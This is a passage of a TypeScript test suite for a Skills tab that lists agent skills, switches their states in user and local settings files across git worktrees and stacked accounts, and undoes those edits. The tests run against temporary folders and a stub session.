/**
 * skills.ts (docs/plans/claude-mcp-plugins-parity.md §3.10, §3.13, §7.4, T13c): the Skills tab over real files, the real settings
 * editor, the real project discovery, a real git worktree and a real clone (over a stand-in for ssh). The session is a small fake
 * with the answers of F17. What touches a task's folder runs with the disclaim switch off and on.
 */
import { afterAll, beforeEach, describe, expect, spyOn, test } from "bun:test";
import * as fsp from "node:fs/promises";
import {
  chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import type { ExtContext, ExtProjectAccess, ExtStackView, SkillImportFile, SkillsOpResult, StackReplacement } from "../../shared/claude-ext.ts";
import type { Harness, HarnessStack } from "../../shared/types.ts";
import type { MirrorReplacement } from "../harness-mirror.ts";
import { rmTestRoot, snapshotTestEnv } from "../test-data-dir.ts";
import type { SettingsFileIo } from "./settings-files.ts";
import type { SkillsDeps } from "./skills.ts";
import type { AccountWrite, CopyOutcome, ExtChange, ExtScope, ExtSession } from "./types.ts";

const WIN = process.platform === "win32";
const restoreEnv = snapshotTestEnv([
  "AGETOR_DATA_DIR", "CLAUDE_CONFIG_DIR", "CODEX_HOME", "HOME", "AGETOR_DISCLAIM_BIN", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_NOSYSTEM",
  "XDG_CONFIG_HOME", "GIT_SSH_COMMAND", "GIT_SSH_VARIANT", "GIT_WORK_TREE",
]);
const ROOT = realpathSync(mkdtempSync(path.join(tmpdir(), "agetor-ext-skills-")));
const DATA_DIR = path.join(ROOT, "data");
process.env.AGETOR_DATA_DIR = DATA_DIR;
process.env.HOME = path.join(ROOT, "home");
process.env.CLAUDE_CONFIG_DIR = path.join(ROOT, "claude-default");
process.env.CODEX_HOME = path.join(ROOT, "codex");
process.env.XDG_CONFIG_HOME = path.join(ROOT, "xdg");
process.env.GIT_CONFIG_GLOBAL = path.join(ROOT, "gitconfig-none");
process.env.GIT_CONFIG_NOSYSTEM = "1";
for (const key of ["AGETOR_DISCLAIM_BIN", "GIT_SSH_COMMAND", "GIT_SSH_VARIANT", "GIT_WORK_TREE"]) delete process.env[key];

const { checkGitAddress, makeSkills, readSkillHeader, skillTurnsOn } = await import("./skills.ts");
const { makeSettingsEdit } = await import("./settings-edit.ts");
const { settingsFileIo } = await import("./settings-files.ts");
const { makeConfigRead } = await import("./config-read.ts");
const { listAgentCapabilities } = await import("../commands.ts");
const { ExtError } = await import("./types.ts");
const { makeAccountWrite, withAcceptedReplacements } = await import("./account-write.ts");
const { getDisclaimSwitch, setDisclaimSwitch } = await import("../disclaim.ts");
const savedSwitch = getDisclaimSwitch();

const stubLog = path.join(ROOT, "disclaim.log");
const stubBin = path.join(ROOT, "disclaim-stub.sh");
writeFileSync(stubBin, `#!/bin/sh\nprintf '%s\\n' "$1" >> '${stubLog}'\nexec "$@"\n`);
chmodSync(stubBin, 0o755);

function disclaim(on: boolean): void {
  if (on) process.env.AGETOR_DISCLAIM_BIN = stubBin;
  else delete process.env.AGETOR_DISCLAIM_BIN;
  setDisclaimSwitch(on);
  writeFileSync(stubLog, "");
}
/** The stand-in for the helper only takes part on macOS, where disclaiming exists. */
const MODES = process.platform === "darwin" ? [false, true] : [false];

afterAll(() => {
  setDisclaimSwitch(savedSwitch);
  restoreEnv();
  rmTestRoot(ROOT, DATA_DIR);
});

function git(args: string[], cwd: string): void {
  const r = Bun.spawnSync(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "init.defaultBranch=main", ...args], { cwd, stdout: "pipe", stderr: "pipe", env: { ...process.env } });
  if (r.exitCode !== 0) throw new Error(`git ${args.join(" ")} failed: ${r.stderr.toString()}`);
}

const TASK: ExtScope = { task: "task-1" };
const ACCOUNT: ExtScope = { harness: "first" };
let dir: string;
let main: string;
let tree: string;
let source: string;
let w: {
  project: ExtProjectAccess;
  harnessId: string;
  stack: ExtStackView | null;
  session: ExtSession | null;
  turnOpen: boolean;
  now: number;
  /** The stack's copy gives the first account's skill switches to the others, over what they hold of their own of the same name. */
  copies: boolean;
  /** What the stack's copy says of itself, over the default. */
  copy?: Partial<CopyOutcome>;
};
let changes: { harnessId: string; change: ExtChange; acting: string | undefined }[];
let capabilityCalls: (string | null)[];
let sessionOps: string[];
/** The folders a copy into a task's folder kept from being removed, and whether the copy was over when each ended. */
let duringCalls: { folder: string | undefined; skillThere: boolean }[];
let n = 0;

beforeEach(() => {
  disclaim(false);
  dir = path.join(ROOT, `case-${++n}`);
  main = path.join(dir, "main");
  tree = path.join(dir, "tree");
  source = path.join(dir, "source");
  for (const d of [main, source, path.join(dir, "first"), path.join(dir, "second"), path.join(dir, "data")]) mkdirSync(d, { recursive: true });
  git(["init"], main);
  git(["commit", "--allow-empty", "-m", "init"], main);
  git(["worktree", "add", "-b", "task", tree], main);
  changes = [];
  capabilityCalls = [];
  sessionOps = [];
  w = { project: "listed", harnessId: "first", stack: null, session: null, turnOpen: false, now: 1_000_000, copies: false };
  duringCalls = [];
});

const importsDir = () => path.join(dir, "data", "claude-ext-imports");
const kept = (): string[] => (existsSync(importsDir()) ? readdirSync(importsDir()) : []);
const userSkill = (name: string, account = "first") => path.join(dir, account, "skills", name);
const projectSkill = (name: string) => path.join(tree, ".claude", "skills", name);

function put(file: string, text: string, mode = 0o644): string {
  mkdirSync(path.dirname(file), { recursive: true });
  writeFileSync(file, text, { mode });
  return file;
}
const skillMd = (name: string, description: string) => `---\nname: ${name}\ndescription: ${description}\n---\n\nDo it.\n`;
const settingsFile = {
  user: (account = "first") => path.join(dir, account, "settings.json"),
  project: () => path.join(tree, ".claude", "settings.json"),
  local: () => path.join(main, ".claude", "settings.local.json"),
  worktree: () => path.join(tree, ".claude", "settings.local.json"),
};
const switches = (file: string, skillOverrides: Record<string, string>) => put(file, `${JSON.stringify({ skillOverrides }, null, 2)}\n`);
const stored = (file: string): Record<string, string> | undefined => (JSON.parse(readFileSync(file, "utf8")) as { skillOverrides?: Record<string, string> }).skillOverrides;

const getHarness = async (id: string): Promise<Harness | null> =>
  id === "first" || id === "second" ? ({ id, kind: "claude-code", label: id, home: path.join(dir, id), env: {} } as unknown as Harness) : null;

/** What the stack's copy does with skill switches: the first account's entries over the other's, which keep the rest of theirs. */
function copySwitches(): boolean {
  if (!w.stack || !w.copies) return !w.stack;
  const first = existsSync(settingsFile.user(w.stack.writeAccount)) ? stored(settingsFile.user(w.stack.writeAccount)) ?? {} : {};
  for (const id of w.stack.members.filter((m) => m !== w.stack!.writeAccount)) {
    const theirs = existsSync(settingsFile.user(id)) ? stored(settingsFile.user(id)) ?? {} : {};
    switches(settingsFile.user(id), { ...theirs, ...first });
  }
  return true;
}

/** The options each account write of a test was given, in order. */
const copyOpts: (Parameters<AccountWrite["withCopy"]>[2])[] = [];

const withCopy: AccountWrite["withCopy"] = async (harnessId, fn, opts) => {
  copyOpts.push(opts);
  const ctx = { writeAccount: w.stack?.writeAccount ?? harnessId, members: w.stack?.members ?? [], mirrorsSettings: w.stack?.mirrorsSettings ?? true };
  await opts?.refuses?.(ctx);
  const result = await fn(ctx);
  const copied = copySwitches();
  // A test sets `w.copy` for what the copy says of itself.
  return { result, copied, stacked: w.stack !== null, kept: [], ...w.copy };
};
const plainAccountWrite: AccountWrite = Object.assign(async <T,>(harnessId: string, fn: Parameters<AccountWrite["withCopy"]>[1]) => (await withCopy(harnessId, fn)).result as T, {
  withCopy,
  check: async () => {},
}) as AccountWrite;

function skills(over: Partial<SkillsDeps> = {}) {
  const accountWrite = plainAccountWrite;
  return makeSkills({
    accountWrite,
    settings: makeSettingsEdit({ accountWrite, getHarness, dataDir: path.join(dir, "data") }),
    sessions: {
      get: async () => {
        if (!w.session) throw new ExtError("ext-no-session", "no session");
        return w.session;
      },
      live: () => (w.session?.kind === "live" ? [w.session] : []),
      turnOpen: () => w.turnOpen,
    },
    listCapabilities: (opts) => {
      capabilityCalls.push(opts.workdir ?? null);
      return listAgentCapabilities(opts);
    },
    resolveRepoRoots: makeConfigRead().resolveRepoRoots,
    getTask: async () => ({ workdir: main, worktreePath: tree }),
    getHarness,
    afterChange: async (harnessId, change, acting) => {
      changes.push({ harnessId, change, acting: acting?.taskId });
      return { waiting: 2, held: true };
    },
    context: async (scope): Promise<ExtContext> => {
      const project = "task" in scope ? w.project : "account";
      return {
        harnessId: w.harnessId, harnessLabel: w.harnessId, email: null, taskId: "task" in scope ? scope.task : null, answeredBy: "files",
        project, scopes: project === "listed" ? ["user", "local", "project"] : ["user"],
        turnOpen: false, hasConversation: false, claudeVersion: "2.1.350", stack: w.stack,
      };
    },
    dataDir: path.join(dir, "data"),
    during: async (folder, work) => {
      const done = await work();
      duringCalls.push({ folder, skillThere: existsSync(path.join(tree, ".claude", "skills")) && readdirSync(path.join(tree, ".claude", "skills")).length > 0 });
      return done;
    },
    now: () => w.now,
    ...over,
  });
}

type OpRow = SkillsOpResult["skills"][number];
const opRow = (name: string, from: string, over: Partial<OpRow> = {}): OpRow =>
  ({ name, display_name: name, description: `About ${name}`, source: from, tokens: 12, state: "on", advertised: true, ...over }) as OpRow;

/** Claude's answers to the two requests; `rows` is read again by each, as a reload finds a new folder. */
function answering(rows: () => OpRow[], kind: ExtSession["kind"] = "live"): ExtSession {
  return {
    kind, harnessId: w.harnessId, taskId: kind === "live" ? "task-1" : undefined, cwd: tree, repoKey: main,
    call: (async (op: string) => {
      sessionOps.push(op);
      if (op === "skills") return { skills: rows() };
      if (op === "reload-skills") return { count: rows().length };
      throw new Error(`unexpected request ${op}`);
    }) as ExtSession["call"],
  };
}

async function refusal(work: Promise<unknown>): Promise<{ code: string; message: string }> {
  try {
    await work;
  } catch (e) {
    if (e instanceof ExtError) return { code: e.code, message: e.message };
    throw e;
  }
  throw new Error("it was not refused");
}

describe("the list", () => {
  test("a session's rows, with where each comes from and what can be done with it", async () => {
    put(path.join(userSkill("mine"), "SKILL.md"), skillMd("mine", "x"));
    put(path.join(projectSkill("shared"), "SKILL.md"), skillMd("shared", "x"));
    switches(settingsFile.user(), { mine: "name-only" });
    switches(settingsFile.local(), { shared: "off" });
    w.session = answering(() => [
      opRow("mine", "userSettings", { state: "name-only", display_name: "Mine" }),
      opRow("shared", "projectSettings", { state: "off" }),
      opRow("tool:do", "plugin"),
      opRow("rules", "policySettings"),
      opRow("simplify", "bundled", { tokens: undefined }),
    ]);
    const got = await skills().list(TASK);
    expect(got.context.answeredBy).toBe("live");
    expect(got.skills.map((s) => [s.name, s.source, s.state, s.tokens, s.path, s.stateScope, s.actions])).toEqual([
      ["mine", "user", "name-only", 12, userSkill("mine"), "user", ["set-state", "open"]],
      ["shared", "project", "off", 12, projectSkill("shared"), "local", ["set-state", "open"]],
      ["tool:do", "plugin", "on", 12, null, "user", []],
      ["rules", "managed", "on", 12, null, "user", []],
      ["simplify", "builtin", "on", null, null, "user", ["set-state"]],
    ]);
    expect(got.skills[0]!.displayName).toBe("Mine");
    expect(got.skills[2]!.sourceLabel).toBe("The plugin tool");
    expect(capabilityCalls).toEqual([]);
  });

  for (const on of MODES) {
    test(`with no session, the account's folder and discovery's project read (disclaimed: ${on})`, async () => {
      put(path.join(userSkill("mine"), "SKILL.md"), skillMd("mine", "The user's own"));
      put(path.join(dir, "elsewhere", "SKILL.md"), skillMd("linked", "Kept elsewhere"));
      symlinkSync(path.join(dir, "elsewhere"), userSkill("linked"));
      mkdirSync(userSkill("no-skill-file"), { recursive: true });
      put(path.join(projectSkill("shared"), "SKILL.md"), skillMd("shared", "The project's"));
      disclaim(on);
      const got = await skills().list(TASK);
      expect(got.context.answeredBy).toBe("files");
      expect(got.skills.map((s) => [s.name, s.description, s.source, s.path])).toEqual([
        ["linked", "Kept elsewhere", "user", userSkill("linked")],
        ["mine", "The user's own", "user", userSkill("mine")],
        ["shared", "The project's", "project", projectSkill("shared")],
      ]);
      expect(capabilityCalls.sort()).toEqual([null, tree].sort());
      if (on) expect(readFileSync(stubLog, "utf8")).not.toBe("");
    });
  }

  test("a SKILL.md that is a link is not read", async () => {
    const secret = put(path.join(dir, "outside.txt"), skillMd("x", "never shown"));
    put(path.join(userSkill("plain"), "SKILL.md"), skillMd("plain", "shown"));
    mkdirSync(userSkill("trap"));
    symlinkSync(secret, path.join(userSkill("trap"), "SKILL.md"));
    expect((await skills().list(ACCOUNT)).skills.map((s) => s.description)).toEqual(["shown"]);
  });

  test("without a session the state is the files', the main checkout's local file over the worktree's own, and a broken file is named and skipped", async () => {
    for (const name of ["a", "b", "c", "d", "e"]) put(path.join(userSkill(name), "SKILL.md"), skillMd(name, name));
    switches(settingsFile.user(), { a: "off", b: "off", c: "name-only", d: "nonsense", e: "off" });
    switches(settingsFile.local(), { a: "name-only", b: "name-only" });
    // Measured on claude 2.1.352 (R2-S12): the main checkout's file wins a key both set; one only the worktree's sets counts.
    switches(settingsFile.worktree(), { a: "user-invocable-only", e: "name-only" });
    put(settingsFile.project(), "{ not json");
    const got = await skills().list(TASK);
    expect(got.skills.map((s) => [s.name, s.state, s.stateScope])).toEqual([
      ["a", "name-only", "local"], ["b", "name-only", "local"], ["c", "name-only", "user"], ["d", "on", "user"], ["e", "name-only", "local"],
    ]);
    expect(got.problems).toEqual([{ path: settingsFile.project(), code: "ext-settings-unparsable" }]);
  });

  test("on a stack's backup, its own switch wins over the first account's, and is switched as the user's", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    for (const name of ["mine", "both", "firsts"]) put(path.join(userSkill(name, "second"), "SKILL.md"), skillMd(name, name));
    switches(settingsFile.user("first"), { both: "name-only", firsts: "off" });
    switches(settingsFile.user("second"), { mine: "off", both: "user-invocable-only" });
    const got = await skills().list(TASK);
    expect(got.skills.map((s) => [s.name, s.state, s.stateScope])).toEqual([
      ["both", "user-invocable-only", "user"], ["firsts", "off", "user"], ["mine", "off", "user"],
    ]);
  });

  test("a task whose folder's .claude is an account's own lists its skills as the account's only, and makes no project skill there", async () => {
    put(path.join(userSkill("mine"), "SKILL.md"), skillMd("mine", "x"));
    put(path.join(projectSkill("there"), "SKILL.md"), skillMd("there", "x"));
    const s = skills({ accountFolders: async () => [path.join(tree, ".claude")] });
    const got = await s.list(TASK);
    expect(got.skills.filter((r) => r.source === "project")).toEqual([]);
    expect((await refusal(s.create(TASK, { name: "new", description: "x", body: "y", scope: "project" }))).code).toBe("invalid");
    expect(existsSync(projectSkill("new"))).toBe(false);
  });

  test("an account has no project skills", async () => {
    put(path.join(userSkill("mine"), "SKILL.md"), skillMd("mine", "x"));
    put(path.join(projectSkill("shared"), "SKILL.md"), skillMd("shared", "x"));
    expect((await skills().list(ACCOUNT)).skills.map((s) => s.name)).toEqual(["mine"]);
  });
});

describe("switching a skill", () => {
  test("each state is stored in skillOverrides, and on removes the entry", async () => {
    w.session = answering(() => [opRow("mine", "userSettings")]);
    for (const state of ["off", "user-invocable-only", "name-only"] as const) {
      const done = await skills().setState(TASK, "mine", { state, scope: "user" });
      expect(done).toMatchObject({ ok: true, changed: true, path: settingsFile.user(), waiting: 2, held: true });
      expect(stored(settingsFile.user())).toEqual({ mine: state });
    }
    expect((await skills().setState(TASK, "mine", { state: "on", scope: "user" })).changed).toBe(true);
    expect(stored(settingsFile.user())?.mine).toBeUndefined();
  });

  test("a project's switch goes to the main checkout's local file", async () => {
    w.session = answering(() => [opRow("shared", "projectSettings")]);
    await skills().setState(TASK, "shared", { state: "off", scope: "local" });
    expect(stored(settingsFile.local())).toEqual({ shared: "off" });
    expect(existsSync(settingsFile.worktree())).toBe(false);
  });

  test("an entry in the worktree's own local file is changed with the main checkout's, which decides and carries the undo", async () => {
    switches(settingsFile.local(), { shared: "off" });
    switches(settingsFile.worktree(), { shared: "off", other: "off" });
    const done = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    expect(done.path).toBe(settingsFile.local());
    expect(stored(settingsFile.local())?.shared).toBeUndefined();
    expect(stored(settingsFile.worktree())).toEqual({ other: "off" });
  });

  test("switched off in the main checkout's local file, the worktree's own entry follows, and no file overrules it", async () => {
    switches(settingsFile.worktree(), { shared: "name-only" });
    const done = await skills().setState(TASK, "shared", { state: "off", scope: "local" });
    expect(done.path).toBe(settingsFile.local());
    expect(done.note).toBeUndefined();
    expect(stored(settingsFile.local())).toEqual({ shared: "off" });
    expect(stored(settingsFile.worktree())).toEqual({ shared: "off" });
  });

  test("switching on where nothing is stored names the file that still switches it off", async () => {
    switches(settingsFile.project(), { shared: "off" });
    const no = await refusal(skills().setState(TASK, "shared", { state: "on", scope: "user" }));
    expect(no).toEqual({ code: "invalid", message: `This skill is switched to off in ${settingsFile.project()}. Switch it on there` });
  });

  test("a change another file overrules is stored, and the answer names the state in force and that file", async () => {
    const overruled = (file: string) => `The change is stored, but Claude goes by ${file}, where this skill is switched to off. Change it there too`;
    const both = () => {
      switches(settingsFile.user(), { shared: "off" });
      switches(settingsFile.local(), { shared: "off" });
    };
    both();
    expect(await skills().setState(TASK, "shared", { state: "name-only", scope: "user" })).toMatchObject({ changed: true, note: overruled(settingsFile.local()) });
    expect(stored(settingsFile.user())).toEqual({ shared: "name-only" });
    both();
    expect(await skills().setState(TASK, "shared", { state: "on", scope: "user" })).toMatchObject({ changed: true, note: overruled(settingsFile.local()) });
    expect(stored(settingsFile.user())?.shared).toBeUndefined();
    // The other way round: with its own entry gone, the repository falls back to the account's.
    both();
    expect(await skills().setState(TASK, "shared", { state: "on", scope: "local" })).toMatchObject({ changed: true, note: overruled(settingsFile.user()) });
    expect(stored(settingsFile.local())?.shared).toBeUndefined();
  });

  test("an overruled change keeps the stack copy's note before its own", async () => {
    switches(settingsFile.local(), { shared: "off" });
    w.copy = { copied: false, note: "Saved on first. It was not copied to second." };
    const got = await skills().setState(TASK, "shared", { state: "name-only", scope: "user" });
    expect(got.note).toBe(`Saved on first. It was not copied to second. The change is stored, but Claude goes by ${settingsFile.local()}, where this skill is switched to off. Change it there too`);
  });

  test("there is no note when the change decides, or the file before it says the same", async () => {
    switches(settingsFile.user(), { shared: "off" });
    switches(settingsFile.project(), { shared: "name-only" });
    expect((await skills().setState(TASK, "shared", { state: "user-invocable-only", scope: "local" })).note).toBeUndefined();
    expect((await skills().setState(TASK, "shared", { state: "user-invocable-only", scope: "user" })).note).toBeUndefined();
  });

  test("plugin and managed skills are refused, and so is one Claude does not have", async () => {
    w.session = answering(() => [opRow("tool:do", "plugin"), opRow("rules", "policySettings")]);
    for (const [name, code] of [["tool:do", "invalid"], ["rules", "invalid"], ["gone", "not-found"]] as const) {
      expect((await refusal(skills().setState(TASK, name, { state: "off", scope: "user" }))).code).toBe(code);
    }
    expect(existsSync(settingsFile.user())).toBe(false);
    expect(changes).toEqual([]);
  });

  test("a backup account's change is stored on the first account and said to be copied once the backup has it, also in safe mode", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: false };
    w.copies = true;
    const done = await skills().setState(TASK, "mine", { state: "off", scope: "user" });
    expect(done).toMatchObject({ writeAccount: "first", mirrored: true, changed: true });
    expect(stored(settingsFile.user("first"))).toEqual({ mine: "off" });
    expect(stored(settingsFile.user("second"))).toEqual({ mine: "off" });
  });

  test("a copy that did not reach the backup is not said to be made", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    const done = await skills().setState(TASK, "mine", { state: "off", scope: "user" });
    expect(done).toMatchObject({ writeAccount: "first", mirrored: false, changed: true });
    expect(stored(settingsFile.user("first"))).toEqual({ mine: "off" });
  });

  test("switched on from a backup, the backup's own entry goes too, and the answer says what the backup holds", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    w.copies = true;
    switches(settingsFile.user("second"), { mine: "off", other: "name-only" });
    const done = await skills().setState(TASK, "mine", { state: "on", scope: "user" });
    expect(done).toMatchObject({ changed: true, mirrored: true, path: settingsFile.user("second") });
    expect(stored(settingsFile.user("second"))).toEqual({ other: "name-only" });
    expect(changes.map((c) => c.change)).toEqual([{ kind: "settings" }]);
    // Asked again, it is so already.
    expect(await skills().setState(TASK, "mine", { state: "on", scope: "user" })).toMatchObject({ changed: false, mirrored: true });
  });

  test("switched on from a backup of a stack of three: what the copy left out on the third account keeps it unmirrored", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second", "third"], mirrorsSettings: true };
    switches(settingsFile.user("second"), { mine: "off" });
    const own = (harnessId: string): StackReplacement => ({ harnessId, label: harnessId, kind: "skill", text: "mine" });
    w.copy = { copied: false, kept: [own("third")], note: "Saved on first. third kept its own skill mine." };
    expect(await skills().setState(TASK, "mine", { state: "on", scope: "user" })).toMatchObject({ mirrored: false, kept: [own("third")] });
    // The asked backup's own entry goes right after the copy, so the copy is told to leave it out of what it says.
    expect(copyOpts.at(-1)?.settled).toEqual([{ harnessId: "second", kind: "skill", text: "mine" }]);
    switches(settingsFile.user("second"), { mine: "off" });
    w.copy = { copied: true };
    expect(await skills().setState(TASK, "mine", { state: "on", scope: "user" })).toMatchObject({ mirrored: true });
  });

  test("S23: the account that became the stack's backup while the switch was made is answered for as a backup", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "second", members: ["second", "first"], mirrorsSettings: true };
    w.copies = true;
    switches(settingsFile.user("first"), { mine: "off" });
    switches(settingsFile.user("second"), { mine: "name-only", other: "off" });
    // Reordered between the look at the stack and the edit, which is made on the first account as it is then.
    const reorder = { get: async () => {
      w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
      throw new ExtError("ext-no-session", "no session");
    }, live: () => [], turnOpen: () => false };
    const done = await skills({ sessions: reorder }).setState(TASK, "mine", { state: "on", scope: "user" });
    expect(done).toMatchObject({ changed: true, writeAccount: "first", mirrored: true });
    expect(done.note).toBeUndefined();
    expect([stored(settingsFile.user("first")), stored(settingsFile.user("second"))]).toEqual([undefined, { other: "off" }]);
    await makeSettingsEdit({ accountWrite: plainAccountWrite, getHarness, dataDir: path.join(dir, "data") }).undo(done.backupId!);
    expect([stored(settingsFile.user("first")), stored(settingsFile.user("second"))]).toEqual([{ mine: "off" }, { mine: "name-only", other: "off" }]);
  });

  test("switched on in the repository while the backup's own file switches it off, the answer names that file", async () => {
    w.harnessId = "second";
    w.stack = { writeAccount: "first", members: ["first", "second"], mirrorsSettings: true };
    switches(settingsFile.user("second"), { shared: "off" });
    const no = await refusal(skills().setState(TASK, "shared", { state: "on", scope: "local" }));
    expect(no).toEqual({ code: "invalid", message: `This skill is switched to off in ${settingsFile.user("second")}. Switch it on there` });
    expect(stored(settingsFile.user("second"))).toEqual({ shared: "off" });
  });
});

describe.skipIf(WIN)("undoing a switch that went into two files", () => {
  /** The editor `skills()` uses, with what a test changes of its file access. */
  const editor = (io: Partial<SettingsFileIo> = {}) => makeSettingsEdit({
    accountWrite: plainAccountWrite, getHarness, dataDir: path.join(dir, "data"), io: { ...settingsFileIo, ...io },
  });
  const bytes = (file: string): string | null => (existsSync(file) ? readFileSync(file, "utf8") : null);
  const both = () => [bytes(settingsFile.local()), bytes(settingsFile.worktree())];
  const CONFLICT = "ext-settings-conflict";

  for (const on of MODES) {
    for (const [held, local, worktree, state] of [
      ["only the worktree's own file holds the skill", null, { shared: "name-only", other: "off" }, "off"],
      ["both files hold it, each with its own state", { shared: "off" }, { shared: "name-only" }, "on"],
      ["both files hold it, and a third state is asked for", { shared: "off", a: "off" }, { shared: "name-only" }, "user-invocable-only"],
      ["only the main checkout's file holds it", { shared: "name-only" }, null, "off"],
      ["the worktree's own file alone changes", null, { shared: "off" }, "on"],
    ] as const) {
      test(`${held}: one undo leaves both files byte for byte as they were (disclaimed: ${on})`, async () => {
        if (local) switches(settingsFile.local(), local);
        if (worktree) switches(settingsFile.worktree(), worktree);
        const before = both();
        disclaim(on);
        const done = await skills().setState(TASK, "shared", { state, scope: "local" });
        expect(done).toMatchObject({ changed: true });
        expect(done.note).toBeUndefined();
        expect(both()).not.toEqual(before);
        await editor().undo(done.backupId!);
        expect(both()).toEqual(before);
      });
    }
  }

  test("either file changed since: the undo is refused, names that file, and changes neither", async () => {
    for (const changed of ["local", "worktree"] as const) {
      switches(settingsFile.local(), { shared: "off" });
      switches(settingsFile.worktree(), { shared: "name-only" });
      const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
      switches(settingsFile[changed](), { since: "off" });
      const now = both();
      const no = await refusal(editor().undo(backupId!));
      expect(no).toEqual({ code: CONFLICT, message: `${settingsFile[changed]()} was changed after that edit, so it was left as it is.` });
      expect(both()).toEqual(now);
    }
  });

  /** A write of the undo that fails, whichever file it is for: the `nth` one. */
  function failingWrites(...nth: number[]): Partial<SettingsFileIo> {
    let count = 0;
    const once = async (work: () => Promise<void>) => {
      count += 1;
      if (nth.includes(count)) throw new Error("the disk is full");
      await work();
    };
    return { write: (file, text) => once(() => settingsFileIo.write(file, text)), remove: (file) => once(() => settingsFileIo.remove(file)) };
  }

  test("the second write of an undo fails: the first file is put back, so nothing changed and the undo can be asked for again", async () => {
    // The main checkout's file was made by the change, so undoing it removes a file, and putting that back writes one.
    switches(settingsFile.worktree(), { shared: "name-only" });
    const before = both();
    const { backupId } = await skills().setState(TASK, "shared", { state: "off", scope: "local" });
    const changed = both();
    for (const nth of [1, 2]) {
      await expect(editor(failingWrites(nth)).undo(backupId!)).rejects.toThrow("the disk is full");
      expect(both()).toEqual(changed);
    }
    await editor().undo(backupId!);
    expect(both()).toEqual(before);
  });

  test("when the first file cannot be put back either, the answer says which file is as it was before the change and which is not", async () => {
    switches(settingsFile.local(), { shared: "off" });
    switches(settingsFile.worktree(), { shared: "name-only" });
    const before = both();
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    const no = await refusal(editor(failingWrites(2, 3)).undo(backupId!));
    expect(no.code).toBe(CONFLICT);
    const undone = both().map((now, i) => now === before[i]);
    expect(undone.filter(Boolean)).toHaveLength(1);
    const [is, isNot] = undone[0] ? [settingsFile.local(), settingsFile.worktree()] : [settingsFile.worktree(), settingsFile.local()];
    expect(no.message).toBe(`Only a part of the change was undone: ${is} is as it was before, and ${isNot} could not be written. Change it there by hand.`);
  });

  test("an undo that was cut short between its two writes can be asked for again, and puts the other file back too", async () => {
    for (const done of ["local", "worktree"] as const) {
      switches(settingsFile.local(), { shared: "off" });
      switches(settingsFile.worktree(), { shared: "name-only" });
      const before = both();
      const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
      const changed = both();
      // What a crash leaves: one file is back, the other still holds the change.
      writeFileSync(settingsFile[done](), before[done === "local" ? 0 : 1]!);
      const half = both();
      // A failure in the second try changes nothing more, and the third one works.
      await expect(editor(failingWrites(1)).undo(backupId!)).rejects.toThrow("the disk is full");
      expect(both()).toEqual(half);
      await editor().undo(backupId!);
      expect(both()).toEqual(before);
      // Both are back: nothing of the change is left to undo, and a file that then holds it again by hand is not touched for the other.
      expect((await refusal(editor().undo(backupId!))).code).toBe(CONFLICT);
      switches(settingsFile[done](), { since: "off" });
      writeFileSync(settingsFile[done === "local" ? "worktree" : "local"](), changed[done === "local" ? 1 : 0]!);
      expect((await refusal(editor().undo(backupId!))).code).toBe(CONFLICT);
    }
  });

  test.skipIf(process.getuid?.() === 0)("the worktree's file cannot be looked at: nothing is put back, and the undo works once it can be", async () => {
    switches(settingsFile.local(), { shared: "off" });
    switches(settingsFile.worktree(), { shared: "name-only" });
    const before = both();
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    const changed = both();
    const folder = path.dirname(settingsFile.worktree());
    chmodSync(folder, 0o000);
    try {
      await refusal(editor().undo(backupId!));
    } finally {
      chmodSync(folder, 0o755);
    }
    expect(both()).toEqual(changed);
    await editor().undo(backupId!);
    expect(both()).toEqual(before);
  });

  test("the first file was saved by someone else before the second write failed: theirs stays", async () => {
    switches(settingsFile.local(), { shared: "off" });
    switches(settingsFile.worktree(), { shared: "name-only" });
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    const changed = both();
    const written: string[] = [];
    const no = await refusal(editor({
      // The second write alone fails: one that put the change back into the first file would go through.
      write: async (file, text) => {
        written.push(file.path);
        if (written.length !== 2) return settingsFileIo.write(file, text);
        switches(written[0]!, { theirs: "off" });
        throw new Error("the disk is full");
      },
    }).undo(backupId!));
    expect(no.code).toBe(CONFLICT);
    expect(stored(written[0]!)).toEqual({ theirs: "off" });
    expect(both().filter((text, i) => text === changed[i])).toHaveLength(1);
  });

  test("a worktree that is gone has no file to put back, so the main checkout's is", async () => {
    switches(settingsFile.worktree(), { shared: "name-only" });
    switches(settingsFile.local(), { shared: "off" });
    const before = bytes(settingsFile.local());
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    rmSync(tree, { recursive: true, force: true });
    await editor().undo(backupId!);
    expect(bytes(settingsFile.local())).toBe(before);
    expect(existsSync(tree)).toBe(false);
  });

  test("a worktree cut again at the same place, or whose local file was deleted, holds nothing of the change: the main checkout's is put back", async () => {
    switches(settingsFile.worktree(), { shared: "name-only" });
    switches(settingsFile.local(), { shared: "off" });
    const before = bytes(settingsFile.local());
    const { backupId } = await skills().setState(TASK, "shared", { state: "on", scope: "local" });
    rmSync(settingsFile.worktree());
    await editor().undo(backupId!);
    expect(bytes(settingsFile.local())).toBe(before);
    expect(existsSync(settingsFile.worktree())).toBe(false);
  });

  test("the second file cannot be changed: the first is as it was, and the switch is refused", async () => {
    switches(settingsFile.worktree(), { shared: "name-only" });
    put(settingsFile.local(), "{ not json");
    const before = both();
